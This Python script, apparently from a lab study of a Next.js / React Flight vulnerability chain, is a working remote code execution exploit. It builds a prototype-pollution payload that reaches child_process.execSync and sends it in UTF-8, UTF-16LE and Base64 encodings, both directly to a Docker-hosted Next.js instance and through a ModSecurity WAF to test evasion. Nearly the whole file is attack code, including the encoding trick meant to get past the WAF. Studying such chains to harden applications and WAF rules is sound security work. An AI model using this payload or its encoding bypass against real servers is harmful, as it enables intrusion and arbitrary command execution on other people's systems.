#!/usr/bin/env python3
"""
Base64 direct-to-Next.js test — bypasses WAF to test if Busboy base64 decoding
actually works for the React Flight RCE payload.

Sends to Next.js directly on the Docker internal network (172.18.0.2:3000),
bypassing the WAF entirely. This tells us: IF a WAF didn't catch it,
would base64-encoded payloads achieve RCE?

Usage:
  python3 test_base64_direct.py [nextjs_addr]
  python3 test_base64_direct.py http://172.18.0.2:3000
"""

import sys, json, uuid, re, warnings, base64
import requests

warnings.filterwarnings("ignore")

NEXTJS = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://172.18.0.2:3000"
WAF    = sys.argv[2].rstrip("/") if len(sys.argv) > 2 else "https://localhost"

GREEN  = "\033[92m"
RED    = "\033[91m"
YELLOW = "\033[93m"
BLUE   = "\033[94m"
CYAN   = "\033[96m"
DIM    = "\033[2m"
BOLD   = "\033[1m"
RESET  = "\033[0m"


def _flight_fields(cmd):
    safe = cmd.replace("\\", "\\\\").replace("'", "\\'")
    prefix = (
        f"var res=process.mainModule.require('child_process')"
        f".execSync('{safe}',{{timeout:5000}}).toString().trim();"
        f"throw Object.assign(new Error('NEXT_REDIRECT'),{{digest:`${{res}}`}});"
    )
    field_0 = json.dumps({
        "then":   "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value":  '{"then": "$B0"}',
        "_response": {
            "_prefix":   prefix,
            "_formData": {"get": "$1:constructor:constructor"},
        },
    })
    return {"0": field_0, "1": '"$@0"'}


def _build_body(fields, charset_name, encode_fn):
    boundary = uuid.uuid4().hex
    parts = b""
    for name, value in fields.items():
        parts += (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{name}"\r\n'
            f"Content-Type: text/plain; charset={charset_name}\r\n\r\n"
        ).encode("ascii")
        parts += encode_fn(value)
        parts += b"\r\n"
    parts += f"--{boundary}--\r\n".encode("ascii")
    return parts, boundary


def _parse_digest(text):
    m = re.search(r'"digest"\s*:\s*"([^"]*)"', text)
    return m.group(1) if m else None


def send_attack(target, cmd, charset, encode_fn):
    fields = _flight_fields(cmd)
    body, boundary = _build_body(fields, charset, encode_fn)
    try:
        r = requests.post(
            f"{target}/",
            data=body,
            headers={
                "Next-Action": "x",
                "Content-Type": f"multipart/form-data; boundary={boundary}",
            },
            verify=False,
            timeout=10,
        )
        return r
    except Exception as e:
        print(f"  {RED}Error: {e}{RESET}")
        return None


COMMANDS = ["id", "whoami", "echo hello", "hostname"]

print(f"\n{BOLD}{BLUE}Base64 Direct-to-Next.js Test{RESET}")
print(f"Next.js : {NEXTJS}")
print(f"WAF     : {WAF}")
print()

# ── Test 1: UTF-8 direct (control) ──────────────────────────────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Test 1: UTF-8 direct to Next.js (control — proves direct path works){RESET}\n")

r = send_attack(NEXTJS, "id", "UTF-8", lambda s: s.encode("utf-8"))
if r:
    print(f"  Status: {r.status_code}")
    digest = _parse_digest(r.text)
    if digest:
        print(f"  {GREEN}RCE confirmed{RESET}: {CYAN}{digest}{RESET}")
    else:
        print(f"  {DIM}{r.text[:300]}{RESET}")
print()

# ── Test 2: UTF-16LE direct (control) ───────────────────────────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Test 2: UTF-16LE direct to Next.js (second control){RESET}\n")

r = send_attack(NEXTJS, "id", "UTF-16LE", lambda s: s.encode("utf-16-le"))
if r:
    print(f"  Status: {r.status_code}")
    digest = _parse_digest(r.text)
    if digest:
        print(f"  {GREEN}RCE confirmed{RESET}: {CYAN}{digest}{RESET}")
    else:
        print(f"  {DIM}{r.text[:300]}{RESET}")
print()

# ── Test 3: Base64 direct to Next.js ────────────────────────────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Test 3: Base64 direct to Next.js — THE KEY TEST{RESET}\n")

for cmd in COMMANDS:
    r = send_attack(NEXTJS, cmd, "Base64", lambda s: base64.b64encode(s.encode("utf-8")))
    if r:
        print(f"  Command: {BOLD}{cmd!r}{RESET}")
        print(f"  Status:  {r.status_code}")
        digest = _parse_digest(r.text)
        if digest:
            print(f"  {GREEN}BASE64 RCE!{RESET}: {CYAN}{digest}{RESET}")
        else:
            print(f"  Response: {DIM}{r.text[:300]}{RESET}")
        print()

# ── Test 4: Base64 through WAF ──────────────────────────────────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Test 4: Base64 through WAF (expect block){RESET}\n")

r = send_attack(WAF, "id", "Base64", lambda s: base64.b64encode(s.encode("utf-8")))
if r:
    print(f"  Status: {r.status_code}")
    if r.status_code == 403:
        print(f"  {RED}WAF BLOCKED{RESET}")
    else:
        digest = _parse_digest(r.text)
        if digest:
            print(f"  {GREEN}RCE through WAF!{RESET}: {CYAN}{digest}{RESET}")
print()

# ── Test 5: Check WAF audit log for base64 block reason ─────────────────
print(f"{BOLD}{'─' * 70}{RESET}")
print(f"{BOLD}Test 5: WAF audit log check{RESET}\n")
print(f"  Run this to see which CRS rules caught the Base64 request:")
print(f"  docker exec vulnerability-chain-study-waf-1 tail -50 /var/log/modsecurity/modsec_audit.log")
print()

print(f"{BOLD}{'=' * 70}{RESET}")
print(f"{BOLD}Summary{RESET}")
print(f"  If Test 3 shows RCE: Busboy's base64Slice correctly decodes the payload,")
print(f"  confirming Base64 is a VIABLE encoding for this exploit at the app layer.")
print(f"  The WAF block is a CRS-specific behavior — AWS WAF may not catch it.")
print()
